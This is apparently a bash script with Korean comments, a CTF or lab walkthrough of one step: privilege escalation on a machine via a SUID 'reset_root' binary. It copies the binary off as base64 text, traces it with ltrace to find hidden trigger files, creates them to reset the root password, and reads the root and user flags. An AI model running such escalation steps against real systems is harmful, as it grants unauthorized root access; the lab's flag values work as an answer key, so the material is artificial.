#!/usr/bin/env bash
# ============================================================
# 05_privesc.sh  —  권한 상승 (SUID reset_root 분석 → root)
# ============================================================

# ------------------------------------------------------------
# [1] reset_root 동작 확인
# ------------------------------------------------------------
/usr/bin/reset_root
#  → CHECKING IF RESET TRIGGERS PRESENT...
#     RESET FAILED, ALL TRIGGERS ARE NOT PRESENT.
#  = "트리거 파일"이 있어야 동작

strings /usr/bin/reset_root
#  (핵심 문자열)
#  RESET TRIGGERS ARE PRESENT, RESETTING ROOT PASSWORD TO: Earth
#  /usr/bin/echo 'root:Earth' | /usr/sbin/chpasswd
#  magic_cipher ...   paleblue / credentials / theEarthisflat (조각)
#  → 트리거 충족 시 root 비밀번호를 'Earth' 로 초기화
#  → 단, 트리거 파일명이 magic_cipher 로 인코딩돼 있어 strings 로는 실제 경로가 안 보임
#     (평문 추측으로 /tmp/paleblue 등을 만들어 봤으나 실패)

# ------------------------------------------------------------
# [2] 정적 분석 한계 → 동적 분석(ltrace)으로 전환
#     서버엔 ltrace/strace/gdb 가 없음 → 바이너리를 칼리로 반출해 분석
# ------------------------------------------------------------

# (2-1) 대상 서버: 바이너리를 Base64 텍스트로 출력 (복사해서 반출)
base64 -w0 /usr/bin/reset_root

# (2-2) 칼리: 텍스트를 파일로 저장 후 디코딩 → 원본 복원
nano reset_root.b64              # (출력한 base64 붙여넣기)
wc -c reset_root.b64             # = 32737
base64 -d reset_root.b64 > reset_root
file reset_root                  # ELF 64-bit LSB executable, x86-64, not stripped
chmod +x reset_root

# (2-3) 칼리: ltrace 로 실제 검사 경로 추적 (ltrace 미설치 시 설치)
#   sudo apt install ltrace
ltrace ./reset_root 2>&1 | grep access
#  → access("/dev/shm/kHgTFI5G", 0) = -1
#     access("/dev/shm/Zw7bV9U5", 0) = -1
#     access("/tmp/kcM0Wewe", 0)     = -1
#  = 진짜 트리거 3개의 경로 (추측 불가능한 난수 이름 → 정적 분석으로 못 뚫은 이유)

# ------------------------------------------------------------
# [3] 대상 서버(리버스 셸)로 돌아가 트리거 생성 → root 전환
# ------------------------------------------------------------
touch /dev/shm/kHgTFI5G /dev/shm/Zw7bV9U5 /tmp/kcM0Wewe
/usr/bin/reset_root
#  → RESET TRIGGERS ARE PRESENT, RESETTING ROOT PASSWORD TO: Earth

su root                          # 비밀번호: Earth
id
#  → uid=0(root) gid=0(root) groups=0(root)

# ------------------------------------------------------------
# [4] 플래그 획득 (root 권한)
# ------------------------------------------------------------
cat /root/root_flag.txt
#  → [root_flag_b0da9554d29db2117b02aa8b66ec492e]

ls -la /home/earth               # user flag 없음 → 다른 경로 탐색
ls /var/earth_web                # db.sqlite3  earth_web  manage.py  secure_message  user_flag.txt
cat /var/earth_web/user_flag.txt
#  → [user_flag_3353b67d6437f07ba7d34afd7d2fc27d]
